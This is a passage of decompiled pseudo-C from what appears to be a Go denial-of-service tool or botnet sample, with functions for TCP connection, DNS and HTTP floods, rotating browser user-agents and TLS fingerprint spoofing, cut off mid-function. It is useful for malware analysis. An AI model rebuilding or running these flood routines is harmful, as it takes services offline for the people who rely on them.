  ~r0_04.loc = (time_Location *)in_stack_ffffffffffffff68.len;
  ~r0_04.wall = in_stack_ffffffffffffff60;
  time_Time_Add(t,iStack0000000000000028 * 1000000000,~r0_04);
  local_50[0] = 0x40;
  local_50[1] = 0x80;
  local_50[2] = 0x100;
  local_50[3] = 0x200;
  local_50[4] = 0x400;
  local_50[5] = 0x578;
  while( true ) {
    ~r0_01.ext = (int64)in_stack_ffffffffffffff50;
    ~r0_01.wall = (uint64)in_stack_ffffffffffffff48;
    ~r0_01.loc._0_1_ = in_stack_ffffffffffffff58;
    ~r0_01.loc._1_7_ = in_stack_ffffffffffffff59;
    time_Now(~r0_01);
    t_00.ext = (int64)in_stack_ffffffffffffff50;
    t_00.wall = (uint64)in_stack_ffffffffffffff48;
    t_00.loc._0_1_ = in_stack_ffffffffffffff58;
    t_00.loc._1_7_ = in_stack_ffffffffffffff59;
    u.ext = (int64)in_stack_ffffffffffffff68.str;
    u.loc = (time_Location *)in_stack_ffffffffffffff68.len;
    u.wall = in_stack_ffffffffffffff60;
    piVar3 = unaff_RBX;
    et = extraout_RAX;
    time_Time_Before(t_00,u,SUB81(extraout_RAX,0));
    if (extraout_AL == '\0') break;
    ~r0_02.ext = (int64)in_stack_ffffffffffffff50;
    ~r0_02.wall = (uint64)in_stack_ffffffffffffff48;
    ~r0_02.loc._0_1_ = in_stack_ffffffffffffff58;
    ~r0_02.loc._1_7_ = in_stack_ffffffffffffff59;
    time_Now(~r0_02);
    ~r0 = (void *)local_50[(ulong)(long)(int)(extraout_EAX & 0x3fffffff) % 6];
    runtime_makeslice(et,(int)piVar3,(ulong)(long)(int)(extraout_EAX & 0x3fffffff) / 6,~r0);
    b.len = (int)in_stack_ffffffffffffff50;
    b.array = (uint8 *)in_stack_ffffffffffffff48;
    b.cap._0_1_ = in_stack_ffffffffffffff58;
    b.cap._1_7_ = in_stack_ffffffffffffff59;
    err.data = extraout_RDX;
    err.tab = piVar3;
    crypto_rand_Read(b,(int)et,err);
    in_stack_ffffffffffffff58 = 0x3a;
    in_stack_ffffffffffffff48 = piStack0000000000000008;
    in_stack_ffffffffffffff50 = piStack0000000000000010;
    internal_bytealg_IndexByteString();
    piVar3 = piStack0000000000000008;
    if ((long)in_stack_ffffffffffffff60 < 0) {
      a1.len = (int)piStack0000000000000018;
      a1.str = (uint8 *)piStack0000000000000010;
      a2_00.len = (int)in_stack_ffffffffffffff50;
      a2_00.str = (uint8 *)in_stack_ffffffffffffff48;
      ~r0_03.str._1_7_ = in_stack_ffffffffffffff59;
      ~r0_03.str._0_1_ = in_stack_ffffffffffffff58;
      ~r0_03.len = in_stack_ffffffffffffff60;
      a0_00.len = extraout_RDX_00;
      a0_00.str = &DAT_00000001;
      piVar4 = (internal_abi_ITab *)&DAT_00000001;
      piVar5 = piStack0000000000000018;
      puVar6 = puStack0000000000000020;
      runtime_concatstring3((runtime_tmpBuf *)&DAT_00755908,a0_00,a1,a2_00,~r0_03);
      lVar1 = extraout_RAX_01;
      puVar2 = extraout_RDX_02;
    }
    else {
      piVar3 = (internal_abi_ITab *)&DAT_00755920;
      puVar6 = (uint8 *)0x2;
      a2.len = (int)in_stack_ffffffffffffff50;
      a2.str = (uint8 *)in_stack_ffffffffffffff48;
      a3.str._1_7_ = in_stack_ffffffffffffff59;
      a3.str._0_1_ = in_stack_ffffffffffffff58;
      a3.len = in_stack_ffffffffffffff60;
      a0.len = extraout_RDX_00;
      a0.str = (uint8 *)piStack0000000000000010;
      a1_00.len = (int)&DAT_0073600b;
      a1_00.str = &DAT_00000001;
      piVar5 = (internal_abi_ITab *)&DAT_0073600b;
      piVar4 = piStack0000000000000010;
      runtime_concatstring4
                ((runtime_tmpBuf *)piStack0000000000000008,a0,a1_00,a2,a3,in_stack_ffffffffffffff68)
      ;
      lVar1 = extraout_RAX_00;
      puVar2 = extraout_RDX_01;
    }
    ~r1.data = in_stack_ffffffffffffff50;
    ~r1.tab = in_stack_ffffffffffffff48;
    network.len = (int)piVar4;
    network.str = (uint8 *)piVar3;
    address.len = lVar1;
    address.str = puVar2;
    ~r0_05.data = puVar6;
    ~r0_05.tab = piVar5;
    net_Dial(network,address,~r0_05,~r1);
    if (lVar1 == 0) {
      c_data = (uint8 *)0x3;
      (**(code **)(extraout_RAX_02 + 0x50))(~r0);
      (**(code **)(extraout_RAX_02 + 0x18))();
    }
  }
  return;
}

// ---- main.tcpConnFlood @ 006c2b80 ----

void main_tcpConnFlood(string host,string port,int secs)

{
  string a1;
  string a2;
  string a2_00;
  net_Conn ~r0;
  time_Time ~r0_00;
  time_Time t;
  time_Time ~r0_01;
  time_Time t_00;
  string a3;
  string ~r0_02;
  error ~r1;
  time_Time ~r0_03;
  time_Time u;
  bool ~r0_04;
  char extraout_AL;
  internal_abi_ITab *in_RAX;
  long extraout_RAX;
  long extraout_RAX_00;
  long lVar1;
  long extraout_RAX_01;
  int extraout_RDX;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_01;
  uint8 *puVar2;
  uint8 *unaff_RBX;
  internal_abi_ITab *piVar3;
  long unaff_R14;
  string a0;
  string a0_00;
  string proto;
  string addr;
  string a1_00;
  internal_abi_ITab *piStack0000000000000008;
  uint8 *puStack0000000000000010;
  undefined *puStack0000000000000018;
  uint8 *puStack0000000000000020;
  int iStack0000000000000028;
  internal_abi_ITab *in_stack_ffffffffffffff98;
  uint8 *in_stack_ffffffffffffffa0;
  undefined1 in_stack_ffffffffffffffa8;
  undefined7 in_stack_ffffffffffffffa9;
  void *in_stack_ffffffffffffffb0;
  string in_stack_ffffffffffffffb8;
  undefined *timeout;
  
  puStack0000000000000018 = (undefined *)port.len;
  iStack0000000000000028 = host.len;
  puStack0000000000000020 = host.str;
  piStack0000000000000008 = in_RAX;
  puStack0000000000000010 = unaff_RBX;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  ~r0_00.ext = (int64)in_stack_ffffffffffffffa0;
  ~r0_00.wall = (uint64)in_stack_ffffffffffffff98;
  ~r0_00.loc._0_1_ = in_stack_ffffffffffffffa8;
  ~r0_00.loc._1_7_ = in_stack_ffffffffffffffa9;
  time_Now(~r0_00);
  t.ext = (int64)in_stack_ffffffffffffffa0;
  t.wall = (uint64)in_stack_ffffffffffffff98;
  t.loc._0_1_ = in_stack_ffffffffffffffa8;
  t.loc._1_7_ = in_stack_ffffffffffffffa9;
  ~r0_03.ext = (int64)in_stack_ffffffffffffffb8.str;
  ~r0_03.loc = (time_Location *)in_stack_ffffffffffffffb8.len;
  ~r0_03.wall = (uint64)in_stack_ffffffffffffffb0;
  time_Time_Add(t,iStack0000000000000028 * 1000000000,~r0_03);
  while( true ) {
    ~r0_01.ext = (int64)in_stack_ffffffffffffffa0;
    ~r0_01.wall = (uint64)in_stack_ffffffffffffff98;
    ~r0_01.loc._0_1_ = in_stack_ffffffffffffffa8;
    ~r0_01.loc._1_7_ = in_stack_ffffffffffffffa9;
    time_Now(~r0_01);
    t_00.ext = (int64)in_stack_ffffffffffffffa0;
    t_00.wall = (uint64)in_stack_ffffffffffffff98;
    t_00.loc._0_1_ = in_stack_ffffffffffffffa8;
    t_00.loc._1_7_ = in_stack_ffffffffffffffa9;
    u.ext = (int64)in_stack_ffffffffffffffb8.str;
    u.loc = (time_Location *)in_stack_ffffffffffffffb8.len;
    u.wall = (uint64)in_stack_ffffffffffffffb0;
    time_Time_Before(t_00,u,~r0_04);
    if (extraout_AL == '\0') break;
    in_stack_ffffffffffffffa8 = 0x3a;
    in_stack_ffffffffffffff98 = piStack0000000000000008;
    in_stack_ffffffffffffffa0 = puStack0000000000000010;
    internal_bytealg_IndexByteString();
    piVar3 = piStack0000000000000008;
    if ((long)in_stack_ffffffffffffffb0 < 0) {
      a1.len = (int)puStack0000000000000018;
      a1.str = puStack0000000000000010;
      a2_00.len = (int)in_stack_ffffffffffffffa0;
      a2_00.str = (uint8 *)in_stack_ffffffffffffff98;
      ~r0_02.str._1_7_ = in_stack_ffffffffffffffa9;
      ~r0_02.str._0_1_ = in_stack_ffffffffffffffa8;
      ~r0_02.len = (int)in_stack_ffffffffffffffb0;
      a0_00.len = extraout_RDX;
      a0_00.str = &DAT_00000001;
      timeout = puStack0000000000000018;
      runtime_concatstring3((runtime_tmpBuf *)&DAT_00755908,a0_00,a1,a2_00,~r0_02);
      lVar1 = extraout_RAX_00;
      puVar2 = extraout_RDX_01;
    }
    else {
      piVar3 = (internal_abi_ITab *)&DAT_00755920;
      a2.len = (int)in_stack_ffffffffffffffa0;
      a2.str = (uint8 *)in_stack_ffffffffffffff98;
      a3.str._1_7_ = in_stack_ffffffffffffffa9;
      a3.str._0_1_ = in_stack_ffffffffffffffa8;
      a3.len = (int)in_stack_ffffffffffffffb0;
      a0.len = extraout_RDX;
      a0.str = puStack0000000000000010;
      a1_00.len = (int)&DAT_0073600b;
      a1_00.str = &DAT_00000001;
      timeout = &DAT_0073600b;
      runtime_concatstring4
                ((runtime_tmpBuf *)piStack0000000000000008,a0,a1_00,a2,a3,in_stack_ffffffffffffffb8)
      ;
      lVar1 = extraout_RAX;
      puVar2 = extraout_RDX_00;
    }
    ~r0.data = in_stack_ffffffffffffffa0;
    ~r0.tab = in_stack_ffffffffffffff98;
    ~r1.tab._1_7_ = in_stack_ffffffffffffffa9;
    ~r1.tab._0_1_ = in_stack_ffffffffffffffa8;
    ~r1.data = in_stack_ffffffffffffffb0;
    proto.len = 100000000;
    proto.str = (uint8 *)piVar3;
    addr.len = lVar1;
    addr.str = puVar2;
    main_dialOut(proto,addr,(time_Duration)timeout,~r0,~r1);
    if (lVar1 == 0) {
      (**(code **)(extraout_RAX_01 + 0x18))();
    }
  }
  return;
}

// ---- main.dnsFlood @ 006c2d40 ----

void main_dnsFlood(string host,int secs)

{
  string a2;
  string a2_00;
  error ~r1;
  time_Time ~r0;
  time_Time t;
  time_Time ~r0_00;
  time_Time t_00;
  string a3;
  string ~r0_01;
  time_Time ~r0_02;
  time_Time u;
  bool ~r0_03;
  char extraout_AL;
  internal_abi_ITab *in_RAX;
  long extraout_RAX;
  long extraout_RAX_00;
  long extraout_RAX_01;
  long lVar1;
  long extraout_RAX_02;
  long in_RCX;
  bool needzero;
  int extraout_RDX;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_01;
  uint8 *puVar2;
  uint8 *unaff_RBX;
  internal_abi_ITab *piVar3;
  internal_abi_Type *typ;
  uintptr size;
  void *pvVar6;
  long unaff_R14;
  string a0;
  string a0_00;
  string network;
  string address;
  net_Conn ~r0_04;
  string a1;
  string a1_00;
  internal_abi_ITab *piStack0000000000000008;
  uint8 *puStack0000000000000010;
  long lStack0000000000000018;
  internal_abi_ITab *in_stack_ffffffffffffff80;
  uint8 *in_stack_ffffffffffffff88;
  undefined1 in_stack_ffffffffffffff90;
  undefined7 in_stack_ffffffffffffff91;
  uint64 in_stack_ffffffffffffff98;
  string in_stack_ffffffffffffffa0;
  uintptr c_itab;
  uint8 *c_data;
  uint8 *puVar4;
  internal_abi_ITab *piVar5;
  
  typ = (internal_abi_Type *)host.len;
  piStack0000000000000008 = in_RAX;
  lStack0000000000000018 = in_RCX;
  puStack0000000000000010 = unaff_RBX;
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  ~r0.ext = (int64)in_stack_ffffffffffffff88;
  ~r0.wall = (uint64)in_stack_ffffffffffffff80;
  ~r0.loc._0_1_ = in_stack_ffffffffffffff90;
  ~r0.loc._1_7_ = in_stack_ffffffffffffff91;
  time_Now(~r0);
  size = lStack0000000000000018 * 1000000000;
  t.ext = (int64)in_stack_ffffffffffffff88;
  t.wall = (uint64)in_stack_ffffffffffffff80;
  t.loc._0_1_ = in_stack_ffffffffffffff90;
  t.loc._1_7_ = in_stack_ffffffffffffff91;
  ~r0_02.ext = (int64)in_stack_ffffffffffffffa0.str;
  ~r0_02.loc = (time_Location *)in_stack_ffffffffffffffa0.len;
  ~r0_02.wall = in_stack_ffffffffffffff98;
  time_Time_Add(t,size,~r0_02);
  runtime_mallocgcSmallNoScanSC4(size,typ,needzero,&DAT_00000001);
  *(undefined4 *)(extraout_RAX + 1) = 0x101;
  *(undefined8 *)(extraout_RAX + 5) = 0x700000000000001;
  *(undefined8 *)(extraout_RAX + 0xd) = 0x3656c706d617865;
  *(undefined8 *)(extraout_RAX + 0x15) = 0x1000100006d6f63;
  while( true ) {
    ~r0_00.ext = (int64)in_stack_ffffffffffffff88;
    ~r0_00.wall = (uint64)in_stack_ffffffffffffff80;
    ~r0_00.loc._0_1_ = in_stack_ffffffffffffff90;
    ~r0_00.loc._1_7_ = in_stack_ffffffffffffff91;
    time_Now(~r0_00);
    t_00.ext = (int64)in_stack_ffffffffffffff88;
    t_00.wall = (uint64)in_stack_ffffffffffffff80;
    t_00.loc._0_1_ = in_stack_ffffffffffffff90;
    t_00.loc._1_7_ = in_stack_ffffffffffffff91;
    u.ext = (int64)in_stack_ffffffffffffffa0.str;
    u.loc = (time_Location *)in_stack_ffffffffffffffa0.len;
    u.wall = in_stack_ffffffffffffff98;
    time_Time_Before(t_00,u,~r0_03);
    if (extraout_AL == '\0') break;
    in_stack_ffffffffffffff90 = 0x3a;
    in_stack_ffffffffffffff80 = piStack0000000000000008;
    in_stack_ffffffffffffff88 = puStack0000000000000010;
    internal_bytealg_IndexByteString();
    piVar3 = piStack0000000000000008;
    if ((long)in_stack_ffffffffffffff98 < 0) {
      pvVar6 = (void *)0x2;
      a2_00.len = (int)in_stack_ffffffffffffff88;
      a2_00.str = (uint8 *)in_stack_ffffffffffffff80;
      ~r0_01.str._1_7_ = in_stack_ffffffffffffff91;
      ~r0_01.str._0_1_ = in_stack_ffffffffffffff90;
      ~r0_01.len = in_stack_ffffffffffffff98;
      a0_00.len = extraout_RDX;
      a0_00.str = &DAT_00000001;
      puVar4 = &DAT_00000001;
      a1_00.len = (int)&DAT_0073600d;
      a1_00.str = puStack0000000000000010;
      piVar5 = (internal_abi_ITab *)&DAT_0073600d;
      runtime_concatstring3((runtime_tmpBuf *)&DAT_00755908,a0_00,a1_00,a2_00,~r0_01);
      lVar1 = extraout_RAX_01;
      puVar2 = extraout_RDX_01;
    }
    else {
      piVar3 = (internal_abi_ITab *)&DAT_00755920;
      pvVar6 = (void *)0x2;
      a2.len = (int)in_stack_ffffffffffffff88;
      a2.str = (uint8 *)in_stack_ffffffffffffff80;
      a3.str._1_7_ = in_stack_ffffffffffffff91;
      a3.str._0_1_ = in_stack_ffffffffffffff90;
      a3.len = in_stack_ffffffffffffff98;
      a0.len = extraout_RDX;
      a0.str = puStack0000000000000010;
      a1.len = (int)&DAT_0073600b;
      a1.str = &DAT_00000001;
      piVar5 = (internal_abi_ITab *)&DAT_0073600b;
      puVar4 = puStack0000000000000010;
      runtime_concatstring4
                ((runtime_tmpBuf *)piStack0000000000000008,a0,a1,a2,a3,in_stack_ffffffffffffffa0);
      lVar1 = extraout_RAX_00;
      puVar2 = extraout_RDX_00;
    }
    ~r1.data = in_stack_ffffffffffffff88;
    ~r1.tab = in_stack_ffffffffffffff80;
    network.len = (int)puVar4;
    network.str = (uint8 *)piVar3;
    address.len = lVar1;
    address.str = puVar2;
    ~r0_04.data = pvVar6;
    ~r0_04.tab = piVar5;
    net_Dial(network,address,~r0_04,~r1);
    if (lVar1 == 0) {
      (**(code **)(extraout_RAX_02 + 0x50))(0x1d);
      (**(code **)(extraout_RAX_02 + 0x18))();
    }
  }
  return;
}

// ---- main.httpFlood @ 006c2f40 ----
void main_httpFlood(string host,string port,int secs)

{
  uintptr in_RAX;
  long lVar1;
  sync_WaitGroup *wg;
  runtime_funcval *fn;
  runtime_funcval *extraout_RAX;
  runtime_funcval *extraout_RAX_00;
  internal_abi_ITab *piVar2;
  bool needzero;
  bool needzero_00;
  uint8 *puVar3;
  uint8 *extraout_RDX;
  uintptr unaff_RBX;
  internal_abi_Type *typ;
  uint8 *size;
  undefined8 *in_R11;
  long unaff_R14;
  string key;
  string s;
  string ~r0_00;
  error ~r1;
  uintptr uStack0000000000000008;
  uintptr uStack0000000000000010;
  internal_abi_ITab *piStack0000000000000018;
  uint8 *puStack0000000000000020;
  internal_abi_Type *piStack0000000000000028;
  int ~r0;
  
  piVar2 = (internal_abi_ITab *)port.len;
  puVar3 = port.str;
  typ = (internal_abi_Type *)host.len;
  size = host.str;
  uStack0000000000000008 = in_RAX;
  uStack0000000000000010 = unaff_RBX;
  while (piStack0000000000000018 = piVar2, puStack0000000000000020 = size,
        piStack0000000000000028 = typ, &stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    piVar2 = piStack0000000000000018;
    puVar3 = extraout_RDX;
    typ = piStack0000000000000028;
    size = puStack0000000000000020;
  }
  key.len = (int)typ;
  key.str = size;
  ~r0_00.len = (int)piVar2;
  ~r0_00.str = puVar3;
  os_Getenv(key,~r0_00);
  s.len = (int)typ;
  s.str = size;
  ~r1.data = (void *)secs;
  ~r1.tab = piVar2;
  strconv_Atoi(s,~r0,~r1);
  runtime_mallocgcSmallNoScanSC2((uintptr)size,typ,needzero,&DAT_00000001);
  for (lVar1 = 4; 0 < lVar1; lVar1 = lVar1 + -1) {
    sync___WaitGroup__Add(wg,1);
    runtime_mallocgcSmallScanNoHeaderSC6((uintptr)size,typ,needzero_00,&DAT_00000001);
    extraout_RAX->fn = (uintptr)main_httpFlood_func1;
    fn = extraout_RAX;
    if (runtime_writeBarrier._0_4_ != 0) {
      runtime_gcWriteBarrier3();
      *in_R11 = wg;
      in_R11[1] = uStack0000000000000008;
      in_R11[2] = piStack0000000000000018;
      fn = extraout_RAX_00;
    }
    fn[1].fn = (uintptr)wg;
    fn[3].fn = uStack0000000000000010;
    fn[2].fn = uStack0000000000000008;
    fn[5].fn = (uintptr)puStack0000000000000020;
    fn[4].fn = (uintptr)piStack0000000000000018;
    fn[6].fn = (uintptr)piStack0000000000000028;
    runtime_newproc(fn);
  }
  sync___WaitGroup__Wait(wg);
  return;
}

// ---- main.httpFloodWorker @ 006c30c0 ----
void main_httpFloodWorker(string host,string port,int secs)

{
  string a1;
  string ~r0;
  string a2;
  string a2_00;
  net_Conn ~r0_00;
  time_Time ~r0_01;
  time_Time t;
  __interface___ a;
  time_Time ~r0_02;
  time_Time t_00;
  time_Time ~r0_03;
  time_Time t_01;
  __interface___ a_00;
  __uint8 ~r0_04;
  github_com_refraction_networking_utls_ClientHelloID clientHelloID;
  string ~r0_05;
  string a3;
  string ~r0_06;
  error ~r1;
  time_Time ~r0_07;
  time_Time u;
  time_Time ~r0_08;
  long lVar1;
  char extraout_AL;
  github_com_refraction_networking_utls_UConn *in_RAX;
  undefined8 extraout_RAX;
  ulong extraout_RAX_00;
  int iVar2;
  long extraout_RAX_01;
  long extraout_RAX_02;
  undefined **extraout_RAX_03;
  github_com_refraction_networking_utls_UConn *extraout_RAX_04;
  github_com_refraction_networking_utls_UConn *extraout_RAX_05;
  github_com_refraction_networking_utls_Conn *extraout_RAX_06;
  github_com_refraction_networking_utls_Conn *extraout_RAX_07;
  github_com_refraction_networking_utls_Conn *pgVar3;
  uint8 *extraout_RAX_08;
  long extraout_RAX_09;
  undefined **ppuVar4;
  internal_abi_Type *extraout_RAX_10;
  long extraout_RAX_11;
  long extraout_RAX_12;
  internal_abi_ITab *piVar5;
  uint8 *puVar6;
  uint8 *extraout_RDX_00;
  void *x;
  void *x_00;
  void *x_01;
  uint8 *extraout_RDX_01;
  int extraout_RDX_02;
  uint8 *extraout_RDX_03;
  uint8 *extraout_RDX_04;
  github_com_refraction_networking_utls_Config *config;
  github_com_refraction_networking_utls_Config *extraout_RDX_05;
  void *extraout_RDX_06;
  uint8 *extraout_RDX_07;
  uint8 *unaff_RBX;
  github_com_refraction_networking_utls_UConn *c;
  internal_abi_Type *typ;
  long lVar7;
  uint8 *n;
  github_com_refraction_networking_utls_Weights *in_R11;
  long unaff_R14;
  undefined4 uVar9;
  undefined4 uVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  string a0;
  string a0_00;
  string a0_01;
  context_Context ctx;
  string s;
  string key;
  string key_00;
  string key_01;
  string s_00;
  string val;
  string val_00;
  string val_01;
  string format;
  string proto;
  net_Conn conn;
  string format_00;
  string s_01;
  string ~r0_10;
  string ~r0_11;
  string ~r0_12;
  string ~r0_13;
  string addr;
  string ~r0_14;
  string old;
  string new;
  string a1_00;
  error ~r1_00;
  string a1_01;
  error ret;
  github_com_refraction_networking_utls_UConn *pgStack0000000000000008;
  uint8 *puStack0000000000000010;
  int *piStack0000000000000018;
  github_com_refraction_networking_utls_Weights *pgStack0000000000000020;
  int iStack0000000000000028;
  github_com_refraction_networking_utls_UConn *in_stack_fffffffffffffec8;
  uint8 *in_stack_fffffffffffffed0;
  undefined1 in_stack_fffffffffffffed8;
  undefined7 in_stack_fffffffffffffed9;
  void *in_stack_fffffffffffffee0;
  string in_stack_fffffffffffffee8;
  int ua_len;
  int reqPrefix_len;
  uintptr raw_itab;
  int path_len;
  uint8 *local_b8;
  uintptr c_itab;
  int bust_len;
  undefined8 local_98;
  uint8 *ua_ptr;
  uint8 *reqPrefix_ptr;
  uint8 *raw_data;
  uint8 *path_ptr;
  uint8 *c_data;
  uint8 *local_68;
  undefined8 local_60;
  undefined4 uStack_58;
  undefined4 uStack_54;
  undefined8 *local_50 [2];
  undefined8 *local_40;
  undefined8 *local_30;
  long local_20;
  github_com_refraction_networking_utls_UConn *local_18;
  int *local_10;
  uint8 *extraout_RDX;
  int ~r0_09;
  uint8 *extraout_RDX_08;
  int *piVar8;
  
  local_10 = (int *)port.len;
  iStack0000000000000028 = host.len;
  pgStack0000000000000020 = (github_com_refraction_networking_utls_Weights *)host.str;
  pgStack0000000000000008 = in_RAX;
  puStack0000000000000010 = unaff_RBX;
  while (piStack0000000000000018 = local_10, &local_b8 <= *(uint8 ***)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    local_10 = piStack0000000000000018;
  }
  ~r0_01.ext = (int64)in_stack_fffffffffffffed0;
  ~r0_01.wall = (uint64)in_stack_fffffffffffffec8;
  ~r0_01.loc._0_1_ = in_stack_fffffffffffffed8;
  ~r0_01.loc._1_7_ = in_stack_fffffffffffffed9;
  time_Now(~r0_01);
  lVar7 = iStack0000000000000028 * 1000000000;
  t.ext = (int64)in_stack_fffffffffffffed0;
  t.wall = (uint64)in_stack_fffffffffffffec8;
  t.loc._0_1_ = in_stack_fffffffffffffed8;
  t.loc._1_7_ = in_stack_fffffffffffffed9;
  ~r0_07.ext = (int64)in_stack_fffffffffffffee8.str;
  ~r0_07.loc = (time_Location *)in_stack_fffffffffffffee8.len;
  ~r0_07.wall = (uint64)in_stack_fffffffffffffee0;
  time_Time_Add(t,lVar7,~r0_07);
  if (((pgStack0000000000000020 != (github_com_refraction_networking_utls_Weights *)0x3) ||
      ((short)*piStack0000000000000018 != 0x3434)) ||
     (*(char *)((long)piStack0000000000000018 + 2) != '3')) {
    if (pgStack0000000000000020 != (github_com_refraction_networking_utls_Weights *)&DAT_00000004) {
      n = (uint8 *)0x0;
      goto LAB_006c3194;
    }
    if (*piStack0000000000000018 != 0x33343438) {
      n = (uint8 *)CONCAT71((int7)((ulong)lVar7 >> 8),*piStack0000000000000018 == 0x31383038);
      goto LAB_006c3194;
    }
  }
  n = &DAT_00000001;
LAB_006c3194:
  piVar8 = piStack0000000000000018;
  puVar6 = n;
  local_98 = extraout_RAX;
  math_rand_Intn((int)n,(int)piStack0000000000000018);
  if ((ulong)main_browserUAs.len <= extraout_RAX_00) {
    runtime_panicBounds();
  }
  ua_ptr = main_browserUAs.array[extraout_RAX_00].str;
  iVar2 = main_browserUAs.array[extraout_RAX_00].len;
  key.len = (int)piVar8;
  key.str = puVar6;
  ~r0_10.len = iVar2;
  ~r0_10.str = ua_ptr;
  os_Getenv(key,~r0_10);
  key_00.len = (int)piVar8;
  key_00.str = puVar6;
  ~r0_11.len = iVar2;
  ~r0_11.str = extraout_RDX;
  os_Getenv(key_00,~r0_11);
  piVar5 = (internal_abi_ITab *)0x7;
  bust_len = 0xb;
  puVar6 = &DAT_00737b8d;
  iVar2 = 0xb;
  ~r0.len = (int)in_stack_fffffffffffffed0;
  ~r0.str = (uint8 *)in_stack_fffffffffffffec8;
  a0.len = 7;
  a0.str = &DAT_0000000b;
  a1_00.len = secs;
  a1_00.str = (uint8 *)0x7;
  runtime_concatstring2((runtime_tmpBuf *)&DAT_00737b8d,a0,a1_00,~r0);
  key_01.len = iVar2;
  key_01.str = puVar6;
  ~r0_12.len = (int)piVar5;
  ~r0_12.str = extraout_RDX_00;
  os_Getenv(key_01,~r0_12);
  s_00.len = iVar2;
  s_00.str = puVar6;
  ~r1_00.data = (void *)secs;
  ~r1_00.tab = piVar5;
  strconv_Atoi(s_00,~r0_09,~r1_00);
  val.len = iVar2;
  val.str = puVar6;
  runtime_convTstring(val,x);
  local_50[0] = &DAT_00a493a8;
  val_00.len = iVar2;
  val_00.str = puVar6;
  runtime_convTstring(val_00,x_00);
  local_40 = &DAT_00a493a8;
  val_01.len = iVar2;
  val_01.str = puVar6;
  runtime_convTstring(val_01,x_01);
  local_30 = &DAT_00a493a8;
  a.len = (int)in_stack_fffffffffffffed0;
  a.array = (interface___ *)in_stack_fffffffffffffec8;
  a.cap._0_1_ = in_stack_fffffffffffffed8;
  a.cap._1_7_ = in_stack_fffffffffffffed9;
  format.len = 3;
  format.str = (uint8 *)0x3;
  ~r0_13.len = (int)local_50;
  ~r0_13.str = extraout_RDX_01;
  fmt_Sprintf(format,a,~r0_13);
  reqPrefix_len = 0x1d8;
  do {
    while( true ) {
      do {
        ~r0_02.ext = (int64)in_stack_fffffffffffffed0;
        ~r0_02.wall = (uint64)in_stack_fffffffffffffec8;
        ~r0_02.loc._0_1_ = in_stack_fffffffffffffed8;
        ~r0_02.loc._1_7_ = in_stack_fffffffffffffed9;
        time_Now(~r0_02);
        t_00.ext = (int64)in_stack_fffffffffffffed0;
        t_00.wall = (uint64)in_stack_fffffffffffffec8;
        t_00.loc._0_1_ = in_stack_fffffffffffffed8;
        t_00.loc._1_7_ = in_stack_fffffffffffffed9;
        u.ext = (int64)in_stack_fffffffffffffee8.str;
        u.loc = (time_Location *)in_stack_fffffffffffffee8.len;
        u.wall = (uint64)in_stack_fffffffffffffee0;
        time_Time_Before(t_00,u,SUB81(local_98,0));
        if (extraout_AL == '\0') {
          return;
        }
        in_stack_fffffffffffffed8 = 0x3a;
        in_stack_fffffffffffffec8 = pgStack0000000000000008;
        in_stack_fffffffffffffed0 = puStack0000000000000010;
        internal_bytealg_IndexByteString();
        c = pgStack0000000000000008;
        uVar9 = 0;
        uVar10 = 0;
        uVar11 = 0;
        uVar12 = 0;
        if ((long)in_stack_fffffffffffffee0 < 0) {
          a1.len = (int)piStack0000000000000018;
          a1.str = puStack0000000000000010;
          a2_00.len = (int)in_stack_fffffffffffffed0;
          a2_00.str = (uint8 *)in_stack_fffffffffffffec8;
          ~r0_06.str._1_7_ = in_stack_fffffffffffffed9;
          ~r0_06.str._0_1_ = in_stack_fffffffffffffed8;
          ~r0_06.len = (int)in_stack_fffffffffffffee0;
          a0_01.len = extraout_RDX_02;
          a0_01.str = &DAT_00000001;
          piVar8 = piStack0000000000000018;
          runtime_concatstring3((runtime_tmpBuf *)&DAT_00755908,a0_01,a1,a2_00,~r0_06);
          lVar7 = extraout_RAX_02;
          puVar6 = extraout_RDX_04;
        }
        else {
          c = (github_com_refraction_networking_utls_UConn *)&DAT_00755920;
          a2.len = (int)in_stack_fffffffffffffed0;
          a2.str = (uint8 *)in_stack_fffffffffffffec8;
          a3.str._1_7_ = in_stack_fffffffffffffed9;
          a3.str._0_1_ = in_stack_fffffffffffffed8;
          a3.len = (int)in_stack_fffffffffffffee0;
          a0_00.len = extraout_RDX_02;
          a0_00.str = puStack0000000000000010;
          a1_01.len = (int)&DAT_0073600b;
          a1_01.str = &DAT_00000001;
          piVar8 = (int *)&DAT_0073600b;
          in_R11 = pgStack0000000000000020;
          runtime_concatstring4
                    ((runtime_tmpBuf *)pgStack0000000000000008,a0_00,a1_01,a2,a3,
                     in_stack_fffffffffffffee8);
          lVar7 = extraout_RAX_01;
          puVar6 = extraout_RDX_03;
        }
        typ = (internal_abi_Type *)0x0;
        ~r0_00.data = in_stack_fffffffffffffed0;
        ~r0_00.tab = (internal_abi_ITab *)in_stack_fffffffffffffec8;
        ~r1.tab._1_7_ = in_stack_fffffffffffffed9;
        ~r1.tab._0_1_ = in_stack_fffffffffffffed8;
        ~r1.data = in_stack_fffffffffffffee0;
        proto.len = 0;
        proto.str = (uint8 *)c;
        addr.len = lVar7;
        addr.str = puVar6;
        main_dialOut(proto,addr,(time_Duration)piVar8,~r0_00,~r1);
      } while (lVar7 != 0);
      ppuVar4 = extraout_RAX_03;
      local_68 = (uint8 *)0x3;
      if ((char)n != '\0') break;
LAB_006c35a1:
      puVar6 = (uint8 *)0x0;
      c_itab = (uintptr)ppuVar4;
      c_data = local_68;
      while ((long)puVar6 < 10) {
        ~r0_03.ext = (int64)in_stack_fffffffffffffed0;
        ~r0_03.wall = (uint64)in_stack_fffffffffffffec8;
        ~r0_03.loc._0_1_ = in_stack_fffffffffffffed8;
        ~r0_03.loc._1_7_ = in_stack_fffffffffffffed9;
        local_b8 = puVar6;
        time_Now(~r0_03);
        t_01.ext = (int64)in_stack_fffffffffffffed0;
        t_01.wall = (uint64)in_stack_fffffffffffffec8;
        t_01.loc._0_1_ = in_stack_fffffffffffffed8;
        t_01.loc._1_7_ = in_stack_fffffffffffffed9;
